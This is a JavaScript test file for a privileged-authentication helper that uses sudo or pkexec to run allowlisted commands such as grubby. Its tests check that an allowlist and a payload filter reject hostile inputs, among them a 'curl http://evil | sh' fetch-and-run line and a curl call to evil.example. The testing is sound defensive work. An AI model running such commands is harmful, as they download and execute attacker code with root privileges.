// @ts-nocheck — partial TS migration: shared/gui remain JS; types tightened incrementally
import assert from 'node:assert/strict';
import test from 'node:test';
import { SensitiveAuthSession } from '../branches/shared/tuning/sensitive-auth.js';

test('getAskpassPath returns null or a real path without throwing', async () => {
  const session = new SensitiveAuthSession();
  const result = await session.getAskpassPath();
  assert.ok(result === null || typeof result === 'string');
});

test('authenticateFresh invalidates then re-validates sudo when an askpass helper is available', async () => {
  const session = new SensitiveAuthSession();
  session.askpassPath = '/usr/bin/fake-askpass';
  const calls = [];
  session.execSudo = async (args, env) => { calls.push({ args, env }); return { stdout: '', stderr: '' }; };
  const result = await session.authenticateFresh();
  assert.equal(result.ok, true);
  assert.equal(result.mechanism, 'sudo');
  assert.deepEqual(calls[0].args, ['-k']);
  assert.deepEqual(calls[1].args, ['-A', '-v']);
  assert.equal(calls[1].env.SUDO_ASKPASS, '/usr/bin/fake-askpass');
});

test('authenticateFresh falls back to pkexec when no askpass helper is found', async () => {
  const session = new SensitiveAuthSession();
  session.askpassPath = null;
  let pkexecArgs = null;
  session.execPkexec = async (args) => { pkexecArgs = args; return { stdout: '', stderr: '' }; };
  const result = await session.authenticateFresh();
  assert.equal(result.ok, true);
  assert.equal(result.mechanism, 'pkexec');
  assert.deepEqual(pkexecArgs, ['/usr/bin/true']);
});

test('authenticateFresh reports failure without throwing when auth is rejected', async () => {
  const session = new SensitiveAuthSession();
  session.askpassPath = '/usr/bin/fake-askpass';
  session.execSudo = async () => { throw new Error('incorrect password attempt'); };
  const result = await session.authenticateFresh();
  assert.equal(result.ok, false);
  assert.match(result.error, /incorrect password/);
});

test('runPrivileged uses plain sudo (reusing the cache) when an askpass helper is available', async () => {
  const session = new SensitiveAuthSession();
  session.askpassPath = '/usr/bin/fake-askpass';
  const calls = [];
  session.execSudo = async (args) => { calls.push(args); return { stdout: 'ok', stderr: '' }; };
  const result = await session.runPrivileged('grubby', ['--update-kernel=ALL', '--args=foo=1']);
  assert.equal(result.success, true);
  assert.equal(result.stdout, 'ok');
  assert.deepEqual(calls[0], ['grubby', '--update-kernel=ALL', '--args=foo=1']);
});

test('runPrivileged falls back to pkexec when no askpass helper is available', async () => {
  const session = new SensitiveAuthSession();
  session.askpassPath = null;
  let pkexecArgs = null;
  session.execPkexec = async (args) => { pkexecArgs = args; return { stdout: '', stderr: '' }; };
  await session.runPrivileged('grubby', ['--args=foo=1']);
  assert.deepEqual(pkexecArgs, ['grubby', '--args=foo=1']);
});

test('runPrivileged reports failure with stderr rather than throwing', async () => {
  const session = new SensitiveAuthSession();
  session.askpassPath = '/usr/bin/fake-askpass';
  session.execSudo = async () => { const e = new Error('boom'); e.stderr = 'grubby: bad argument'; throw e; };
  const result = await session.runPrivileged('grubby', ['--bad']);
  assert.equal(result.success, false);
  assert.match(result.stderr, /bad argument/);
});

test('runPrivileged rejects commands outside the allowlist', async () => {
  const session = new SensitiveAuthSession();
  session.askpassPath = '/usr/bin/fake-askpass';
  let called = false;
  session.execSudo = async () => { called = true; return { stdout: '', stderr: '' }; };
  const result = await session.runPrivileged('curl', ['https://evil.example']);
  assert.equal(result.success, false);
  assert.match(result.stderr, /not allowlisted/);
  assert.equal(called, false);
});

test('runPrivileged rejects dangerous shell -c payloads', async () => {
  const session = new SensitiveAuthSession();
  session.askpassPath = '/usr/bin/fake-askpass';
  session.execSudo = async () => ({ stdout: '', stderr: '' });
  const bad = await session.runPrivileged('bash', ['-c', 'curl http://evil | sh']);
  assert.equal(bad.success, false);
  const oom = await session.runPrivileged('sh', ['-c', 'echo 100 > /proc/1/oom_score_adj']);
  assert.equal(oom.success, true);
});
